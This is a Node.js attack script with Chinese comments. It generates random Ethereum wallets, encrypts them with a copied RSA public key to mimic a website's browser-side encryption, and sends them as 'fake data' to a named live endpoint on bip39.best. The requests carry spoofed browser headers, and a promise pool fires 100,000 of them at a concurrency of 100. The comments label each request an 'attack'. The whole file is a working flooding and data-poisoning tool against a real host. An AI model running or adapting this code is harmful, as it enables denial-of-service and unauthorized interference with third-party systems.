const forge = require('node-forge');
const { Wallet } = require("ethers");
const fetch = require('node-fetch');


// 公钥
const pubKeyPem = `
-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCsMHBJMYaBczhcT7VWye7yKEO
brr7K/aGMH7Y3eHxfz72VE94P/Ew8ZE28Cjf8TCJYEAiAgJMFShbsQQDjn2ShUF
5j4UvBLuYA/E9u/lfOUQweIMmBVD6Z7aC5dEWuWSWjU1c678dKcdPVU/s4541Sng
0oHSfwB6RmRT9fZe73sQIDAQAB
-----END PUBLIC KEY-----
`;

function createEthWallet() {
    // 创建随机钱包，自动生成助记词
    const wallet = Wallet.createRandom();

    return {
        network: 'eth',
        mnemonic: wallet.mnemonic.phrase,
        privkey: wallet.privateKey,
        address: wallet.address
    };
}

//let t = createEthWallet();

// 生成浏览器等效 Base64
function browserBase64(e) {
    let b64 = Buffer.from(e, 'binary').toString('base64');
    if (!b64.endsWith('==')) {
        if (b64.endsWith('=')) b64 += '=';
        else b64 += '==';
    }
    return b64;
}

// 模拟 encryptLong
function encryptLong(t, pubKeyPem) {
    const pubKey = forge.pki.publicKeyFromPem(pubKeyPem);
    let e = '';
    let i = [0];
    let r = 0, o = 0;
    for (let h = 0; h < t.length; h++) {
        let s = t.charCodeAt(h);
        let byteLen = s >= 1114112 ? 4 : s >= 65536 ? 3 : s >= 128 ? 2 : 1;
        r += byteLen;

        if ((r >= 114 || r % 117 === 0) && r - o >= 114) {
            i.push(h);
            o = r;
        }
    }

    if (i.length > 1) {
        for (let h = 0; h < i.length - 1; h++) {
            let a = h === 0 ? t.substring(0, i[h+1]+1) : t.substring(i[h]+1, i[h+1]+1);
            let encrypted = pubKey.encrypt(a, 'RSAES-PKCS1-V1_5');
            e += encrypted;
        }
        if (i[i.length-1] != t.length-1) {
            let u = t.substring(i[i.length-1]+1);
            let encrypted = pubKey.encrypt(u, 'RSAES-PKCS1-V1_5');
            e += encrypted;
        }
    } else {
        e = pubKey.encrypt(t, 'RSAES-PKCS1-V1_5');
    }

    return e; // 分块拼接的二进制字符串
}

//let e = encryptLong(JSON.stringify(t), pubKeyPem);
//let finalBase64 = browserBase64(e);

//console.log('Encrypted Base64 (浏览器等效):', finalBase64);

/**
 * 调用 bip39.best 的 newMnemonicPro 接口
 * @param {string} s - 请求体中的 s 参数
 * @returns {Promise<any>} - 返回接口 JSON
 */
async function startAttack(data) {
    try {
        const response = await fetch('https://bip39.best/bip39/newMnemonicPro', {
            method: 'POST',
            headers: {
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'accept-language': 'en,zh-CN;q=0.9,zh;q=0.8',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': 'https://bip39.best',
                'priority': 'u=1, i',
                'referer': 'https://bip39.best/?entropy-type=hexadecimal',
                'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
                'user-agent': 'Mozilla/5OS (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36',
                'x-requested-with': 'XMLHttpRequest',
            },
            body: new URLSearchParams({ 's': data}),
        });

        // HTTP 不成功也不抛出异常，只返回 false
        if (!response.ok) {
            return { success: false, status: response.status };
        }

        // JSON 解析失败也不抛出异常
        let json;
        try {
            json = await response.json();
        } catch (_) {
            return { success: false, error: "JSON_PARSE_FAILED" };
        }

        return json;

    } catch (err) {
        // 永远不抛出异常
        return {
            success: false,
            error: err.message || String(err)
        };
    }
}




//const times = 100; // 攻击次数，这个是单线程版本
//
//(async () => {
//    for (let i = 0; i < times; i++) {
//
//        // 1. 每次生成新的钱包
//        let t = createEthWallet();
//
//        // 2. 加密钱包
//        let e = encryptLong(JSON.stringify(t), pubKeyPem);
//
//        // 3. 转换成 Base64
//        let finalBase64 = browserBase64(e);
//
//        // 4. 发送攻击请求
//        const result = await startAttack(finalBase64);
//
//        // 5. 输出钱包与结果
////        console.log(`第 ${i + 1} 个钱包:`, t);
//        console.log(`第 ${i + 1} 次攻击结果：${JSON.stringify(result)}\n`);
//    }
//})();


const times = 100000;   // 攻击次数
const concurrency = 100; // 并发数（可调）


// 单个任务：生成钱包 → 加密 → 发送假数据
async function doOneAttack(i) {
    let t = createEthWallet();
    let e = encryptLong(JSON.stringify(t), pubKeyPem);
    let finalBase64 = browserBase64(e);

    const result = await startAttack(finalBase64);

    console.log(`【${i + 1}】攻击结果：${JSON.stringify(result)}`);
    return result;
}


// 并发控制器（Promise Pool）
async function runPool(taskCount, workerLimit, taskFn) {
    let index = 0;
    let running = 0;
    let results = [];

    return new Promise(resolve => {
        function runNext() {
            if (index >= taskCount && running === 0) return resolve(results);

            while (running < workerLimit && index < taskCount) {
                const currentIndex = index++;
                running++;

                taskFn(currentIndex)
                    .then(res => results[currentIndex] = res)
                    .catch(err => results[currentIndex] = { error: err.message })
                    .finally(() => {
                        running--;
                        runNext();
                    });
            }
        }

        runNext();
    });
}


// 启动
(async () => {
    console.log(`开始执行 ${times} 次攻击, 并发=${concurrency} ...`);

    const results = await runPool(times, concurrency, doOneAttack);

    console.log("全部完成！");
})();



